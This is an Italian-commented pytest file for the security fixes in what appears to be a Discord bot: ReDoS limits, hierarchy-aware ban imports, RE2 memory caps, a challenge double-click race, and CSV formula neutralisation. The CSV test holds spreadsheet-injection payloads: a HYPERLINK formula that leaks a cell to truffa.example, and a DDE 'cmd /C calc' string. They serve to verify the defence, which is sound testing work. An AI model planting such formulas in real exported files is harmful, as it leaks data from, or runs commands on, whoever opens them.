"""
tests/test_sicurezza_iniezioni_sc1.py
=====================================
Correzioni di sicurezza SC1 (iniezioni tecniche, #150): ReDoS del bottone «Traduci», ban dell'import JSON sopra la
gerarchia, formule nei CSV, memoria delle regex degli admin, doppio «Accetta» nelle sfide.
Funzioni coperte: SPEC §5.13, §4 (backup), §9 (sfide)
"""
import time

import pytest

from core import moderazione_traduci as mt


def test_traduci_testo_ostile_non_blocca():
    mt.riconosci("x", "it")  # l'indice dei modelli si costruisce una volta sola: non e' il confronto
    for testo in (
        "Segnaposto: " + (", , , , , , , " * 20)[:100] + "§",
        ("a" * 10_000),
        (", " * 5_000),
        ("{x} " * 2_500),
    ):
        inizio = time.monotonic()
        mt.riconosci(testo, "it")
        assert time.monotonic() - inizio < 0.2


def test_traduci_modello_con_segnaposti_resta_uguale():
    from core import i18n
    cat = i18n.carica_catalogo()["it"]
    provati = 0
    for chiave, testo in cat.items():
        if not isinstance(testo, str) or "{" not in testo:
            continue
        try:
            scritto = i18n.t(chiave, "it", **{n: "VAL" for n in mt._PLACEHOLDER.findall(testo)})
        except Exception:
            continue
        trovato = mt.riconosci(scritto, "it")
        if trovato is not None and len(set(mt._PLACEHOLDER.findall(testo))) == len(mt._PLACEHOLDER.findall(testo)):
            assert set(trovato[1]) == set(mt._PLACEHOLDER.findall(cat[trovato[0]]))
            provati += 1
    assert provati > 20


# ---------------------------------------------------------------- SC1-2: import dei ban e gerarchia
import asyncio
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock


class _Ruolo:
    def __init__(self, pos):
        self.position = pos

    def __ge__(self, altro):
        return self.position >= altro.position

    def __lt__(self, altro):
        return self.position < altro.position


def _carica_ban(membri: dict, tetto_pos=5, bot_pos=30, owner_id=1):
    from core.backup_struttura_logic import Caricatore
    guild = MagicMock()
    guild.ban = AsyncMock()
    guild.owner_id = owner_id
    guild.me = SimpleNamespace(top_role=_Ruolo(bot_pos))
    guild.get_member = lambda i: membri.get(i)
    dati = {"ban": [{"user_id": i, "motivo": "x"} for i in (*membri, 999)]}
    tetto = None if tetto_pos is None else _Ruolo(tetto_pos)
    c = Caricatore(guild, dati, {"ban"}, pausa=AsyncMock(), tetto=tetto)
    r = asyncio.run(c.esegui())
    return guild, r


def _membro(i, pos):
    return SimpleNamespace(id=i, top_role=_Ruolo(pos))


def test_import_ban_salta_chi_sta_sopra_chi_carica():
    guild, r = _carica_ban({111: _membro(111, 20), 112: _membro(112, 5), 113: _membro(113, 2)})
    bannati = [c.args[0].id for c in guild.ban.call_args_list]
    assert bannati == [113, 999]  # 999 non e' nel server: si banna
    assert r.saltati == 2
    assert any(getattr(n, "chiave", "") == "backup_nota_ban_gerarchia" for n in r.note)
    assert "2" in r.testo("it") and "ban non applicati" in r.testo("it")


def test_import_ban_salta_owner_e_sopra_il_bot():
    guild, r = _carica_ban({1: _membro(1, 1), 50: _membro(50, 40), 51: _membro(51, 30)}, tetto_pos=None)
    assert [c.args[0].id for c in guild.ban.call_args_list] == [999]
    assert r.saltati == 3


# ---------------------------------------------------------------- SC1-3: formule nei CSV
def test_csv_backup_neutralizza_formule():
    import csv
    import io
    from core.backup_struttura_logic import esporta
    pericolosa = '=HYPERLINK("https://truffa.example/?"&A1;"premi")'
    for cosa, riga in (
        ("reazioni", {"emoji": "x", "user_id": 1, "nome": pericolosa}),
        ("ban", {"user_id": 2, "nome": "+cmd|' /C calc'!A0", "motivo": "@SUM(1)"}),
        ("ruoli", {"nome": "-2+3", "colore": 0, "permessi": 0}),
        ("canali", {"nome": "\t=1+1", "topic": "=1+1"}),
    ):
        dati, est = esporta(cosa, "csv", [riga])
        assert est == "csv"
        for r in list(csv.reader(io.StringIO(dati.decode())))[1:]:
            for c in r:
                assert c[:1] not in ("=", "+", "-", "@", "\t", "\r") or c.lstrip("-").isdigit(), f"{cosa}: {c!r}"


def test_csv_verifica_tentativi_neutralizza_formule():
    from core.inviti_export_logic import neutralizza_cella
    import inspect
    from cogs.security import verify
    assert "neutralizza_cella" in inspect.getsource(verify), "il CSV dei tentativi non usa neutralizza_cella"
    assert neutralizza_cella("\t=1") == "'\t=1"


# ---------------------------------------------------------------- SC1-4: RE2 con tetto di memoria
ENORME = r"\pL{1,200}"  # compila con il tetto standard di RE2 (8 MiB), non con mezzo MiB


def test_regex_utente_ha_il_tetto_di_memoria():
    import re2
    from core.regex_utente import compila
    re2.compile(ENORME)  # senza tetto passa
    with pytest.raises(Exception):
        compila(ENORME)
    assert compila("(?i)ab").search("xAB")


def test_ogni_punto_delle_regex_utente_rifiuta_l_espressione_enorme():
    from core import autoresponder_logic, automod_innesco_logic, message_log_logic, tag_script_logic
    from core.automod_regole_logic import RegolaNonValida, controlla_regex
    from core.moderation_ricerca_logic import ErroreTesto, compila_nome
    with pytest.raises(RegolaNonValida):
        controlla_regex(ENORME)
    assert message_log_logic.regex_non_valida(ENORME)
    with pytest.raises(ErroreTesto):
        compila_nome("re:" + ENORME)
    for compila in (automod_innesco_logic._regex, message_log_logic._compila, tag_script_logic._compila,
                    autoresponder_logic._compila):
        with pytest.raises(Exception):
            compila(ENORME)


def test_nessun_re2_compile_fuori_dal_punto_unico():
    import pathlib
    import re
    radice = pathlib.Path(__file__).resolve().parent.parent
    fuori = []
    for cartella in ("core", "cogs", "web"):
        for f in (radice / cartella).rglob("*.py"):
            if f.name == "regex_utente.py":
                continue
            if re.search(r"\bre2\.compile\(", f.read_text(encoding="utf-8")):
                fuori.append(str(f.relative_to(radice)))
    assert not fuori, f"re2.compile senza tetto di memoria in: {fuori}"


# ---------------------------------------------------------------- SC1-5: doppio «Accetta» nelle sfide
@pytest.mark.asyncio
async def test_doppio_accetta_sposta_la_posta_una_volta_sola(monkeypatch):
    import cogs.fun.sfide as modulo
    from tests.support.discord_fakes import fake_guild, fake_interaction, fake_member

    chiamate = []

    async def regola(*args):
        chiamate.append(args)
        await asyncio.sleep(0.05)
        return SimpleNamespace(esito=modulo.EsitoPosta.FATTO, importo=30)

    async def lento(*args, **kwargs):
        await asyncio.sleep(0.3)  # dopo la posta: la finestra in cui il secondo clic passava
        return "testo"

    monkeypatch.setattr(modulo, "duelli_repo", SimpleNamespace(regola=regola))
    monkeypatch.setattr(modulo, "testo_per", lento)
    a, b = fake_member(1), fake_member(2)
    view = modulo.DuelloView(100, a, b, 30, "coin")
    primo = fake_interaction(guild=fake_guild(100), user=b)
    secondo = fake_interaction(guild=fake_guild(100), user=b)
    for i in (primo, secondo):
        i.response.edit_message = AsyncMock()
    t1 = asyncio.create_task(view.accetta.callback(primo))
    await asyncio.sleep(0.15)
    t2 = asyncio.create_task(view.accetta.callback(secondo))
    await asyncio.gather(t1, t2)
    assert len(chiamate) == 1
    assert secondo.response.send_message.await_args.kwargs["ephemeral"] is True
